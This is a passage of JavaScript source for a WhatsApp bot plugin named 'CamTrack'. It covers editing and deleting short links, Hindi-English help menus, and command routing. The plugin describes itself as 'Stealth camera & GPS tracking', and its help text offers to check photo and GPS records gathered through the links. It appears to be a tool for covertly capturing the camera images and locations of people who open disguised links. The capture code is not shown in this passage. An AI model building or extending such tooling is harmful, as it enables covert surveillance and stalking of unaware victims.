  await reactSafe(context, '⏳');

  try {
    const apiUrl = `${getApiBaseUrl()}/api/links/${encodeURIComponent(shortCode)}`;
    const body = {
      phoneNumber: senderNumber,
      deviceId: `wa-${senderNumber}`,
      long_url: newUrl
    };
    if (savedToken) body.botToken = savedToken;

    const response = await axios.patch(apiUrl, body, { timeout: 15000, headers: BOT_HEADERS });

    if (!response.data || !response.data.success) {
      throw new Error(response.data?.error || 'Edit failed');
    }

    await reactSafe(context, '✅');
    await context.reply(
      `✅ Link *${shortCode}* ka target change ho gaya!\n\n🎯 *New Target:* ${newUrl}`
    );
  } catch (err) {
    console.error('[CamTrack:edit Error]:', err.message);
    await reactSafe(context, '❌');
    await context.reply(`❌ *Error:* ${err.response?.data?.error || err.message}`);
  }
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: del
// ─────────────────────────────────────────────────────────────
async function handleDel(sock, msg, args, context) {
  const shortCode = extractShortCode(args[0]);
  const senderNumber = extractSenderNumber(msg, context);
  const prefix = context?.prefix || '.';
  const savedToken = getSavedToken(senderNumber);

  if (!shortCode) {
    await reactSafe(context, '❌');
    return await context.reply(`❌ *Usage:* ${prefix}camdel <shortCode>`);
  }

  await reactSafe(context, '⏳');

  try {
    let apiUrl = `${getApiBaseUrl()}/api/links/${encodeURIComponent(shortCode)}?phoneNumber=${encodeURIComponent(senderNumber)}&deviceId=wa-${encodeURIComponent(senderNumber)}`;
    if (savedToken) {
      apiUrl += `&botToken=${encodeURIComponent(savedToken)}`;
    }

    const response = await axios.delete(apiUrl, { timeout: 15000, headers: BOT_HEADERS });

    if (response.data && response.data.success) {
      await reactSafe(context, '✅');
      await context.reply(`🗑️ Link *${shortCode}* aur uske records delete ho gaye.`);
    } else {
      throw new Error(response.data?.error || 'Deletion failed');
    }
  } catch (err) {
    await reactSafe(context, '❌');
    await context.reply(`❌ *Error:* ${err.response?.data?.error || err.message}`);
  }
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: help / menu (with buttons)
// ─────────────────────────────────────────────────────────────
async function handleHelp(sock, msg, args, context) {
  const prefix = context?.prefix || '.';
  const botName = context?.botName || 'Bot';

  await reactSafe(context, 'ℹ️');

  const helpText =
`🛡️ *CAMTRACK SYSTEM*
👑 VIP Professional Toolkit
━━━━━━━━━━━━━━━━━━━━━━

📌 *1. Create New Link*
↳ ${prefix}camshort <url> [alias]
↳ Example: ${prefix}camshort https://google.com mylink

📌 *2. List My Links*
↳ ${prefix}cammylinks

📌 *3. Check Record (Photo/GPS)*
↳ ${prefix}camcheck <code>

📌 *4. Edit Target URL*
↳ ${prefix}camedit <code> <new_url>

📌 *5. Delete Link & Data*
↳ ${prefix}camdel <code>

🔐 *6. Pair Account Permanently*
↳ ${prefix}settoken AGBOT.xxx

🔑 *7. Get Number + Private Key*
↳ ${prefix}settoken key  _(ya ${prefix}camtrack mykey)_

🗑️ *8. Delete Saved Token*
↳ ${prefix}cleartoken

💡 *Tip:* Link banane ke baad aapko direct Copy aur Check ke buttons mil jayenge.`;

  return await sendButtonsSafe(context, {
    title: `⚡ ${botName} HELP MENU`,
    text: helpText,
    footer: '🔒 Secure Tracking Portal',
    buttons: [
      { type: 'reply', displayText: '📋 My Links', id: `${prefix}camtrack mylinks` },
      { type: 'reply', displayText: '🔑 My Private Key', id: `${prefix}camtrack mykey` },
      { type: 'url', displayText: '🌐 WA Channel', url: WA_CHANNEL }
    ]
  });
}

// ─────────────────────────────────────────────────────────────
// SUBCOMMAND: fallback menu (with buttons)
// ─────────────────────────────────────────────────────────────
async function handleFallback(sock, msg, args, context) {
  const prefix = context?.prefix || '.';
  const botName = context?.botName || 'Bot';

  await reactSafe(context, '🤖');

  const fallbackText =
`Welcome to the *Professional Tracking System*.

Naya link banane ke liye likhein:
👉 ${prefix}camshort <url>

Ya madad ke liye neeche buttons use karein:`;

  return await sendButtonsSafe(context, {
    title: '🤖 CAMTRACK SYSTEM',
    text: fallbackText,
    footer: `⚡ Powered by ${botName}`,
    buttons: [
      { type: 'reply', displayText: '🛠️ Help Menu', id: `${prefix}camtrack help` },
      { type: 'reply', displayText: '🔑 My Private Key', id: `${prefix}camtrack mykey` },
      { type: 'url', displayText: '🌐 WA Channel', url: WA_CHANNEL }
    ]
  });
}

// ─────────────────────────────────────────────────────────────
// MAIN EXPORT
// ─────────────────────────────────────────────────────────────
module.exports = {
  name: 'camtrack',
  aliases: [
    'cam',
    'short', 'camlink', 'camshort', 'camcreate', 'camnew',
    'mylinks', 'cammylinks', 'camlist',
    'camcheck',
    'camedit', 'camupdate',
    'camdel', 'camdelete', 'camremove',
    'camhelp', 'cammenu',
    'settoken', 'linktoken', 'cleartoken',
    'mykey', 'camkey'
  ],
  category: 'Utility',
  description: 'Stealth camera & GPS tracking — .camshort / .camcheck / .cammylinks / .camedit / .camdel / .settoken / .mykey',
  usage: '.camshort <url> | .camcheck <code> | .cammylinks | .camedit <code> <url> | .camdel <code> | .settoken | .mykey',

  async execute(sock, msg, args, context) {
    let sub = (args[0] || '').toLowerCase();
    let rest = args.slice(1);

    const msgText = (
      context?.text ||
      msg?.text ||
      msg?.message?.conversation ||
      msg?.message?.extendedTextMessage?.text ||
      ''
    ).trim();
    const prefix = context?.prefix || '.';
    let invoked = (context?.command || context?.cmd || '').toLowerCase();
    if (!invoked && msgText.startsWith(prefix)) {
      invoked = msgText.slice(prefix.length).trim().split(/\s+/)[0].toLowerCase();
    }

    const directMap = {
      short: 'short',
      camlink: 'short',
      camshort: 'short',
      camcreate: 'short',
      camnew: 'short',
      create: 'short',
      new: 'short',
      mylinks: 'mylinks',
      cammylinks: 'mylinks',
      camlist: 'mylinks',
      list: 'mylinks',
      all: 'mylinks',
      my: 'mylinks',
      camcheck: 'check',
      check: 'check',
      get: 'check',
      show: 'check',
      camedit: 'edit',
      camupdate: 'edit',
      edit: 'edit',
      update: 'edit',
      camdel: 'del',
      camdelete: 'del',
      camremove: 'del',
      del: 'del',
      delete: 'del',
      remove: 'del',
      rm: 'del',
      settoken: 'settoken',
      linktoken: 'settoken',
      cleartoken: 'cleartoken',
      mykey: 'mykey',
      camkey: 'mykey',
      key: 'mykey',
      camhelp: 'help',
      cammenu: 'help',
      help: 'help',
      menu: 'help'
    };

    if (invoked && invoked !== 'cam' && invoked !== 'camtrack' && directMap[invoked]) {
      sub = directMap[invoked];
      rest = args;
    } else if (sub && directMap[sub]) {
      sub = directMap[sub];
    }

    switch (sub) {
      case 'short':
        return handleShort(sock, msg, rest, context);

      case 'check':
        return handleCheck(sock, msg, rest, context);

      case 'mylinks':
        return handleList(sock, msg, rest, context);

      case 'edit':
        return handleEdit(sock, msg, rest, context);

      case 'del':
        return handleDel(sock, msg, rest, context);

      case 'settoken':
        return handleSetToken(sock, msg, rest, context);

      case 'cleartoken':
        return handleClearToken(sock, msg, rest, context);

      case 'mykey':
        return handleMyKey(sock, msg, rest, context);

      case 'help':
      case '':
        return handleHelp(sock, msg, rest, context);

      default:
        return handleFallback(sock, msg, rest, context);
    }
  }
};
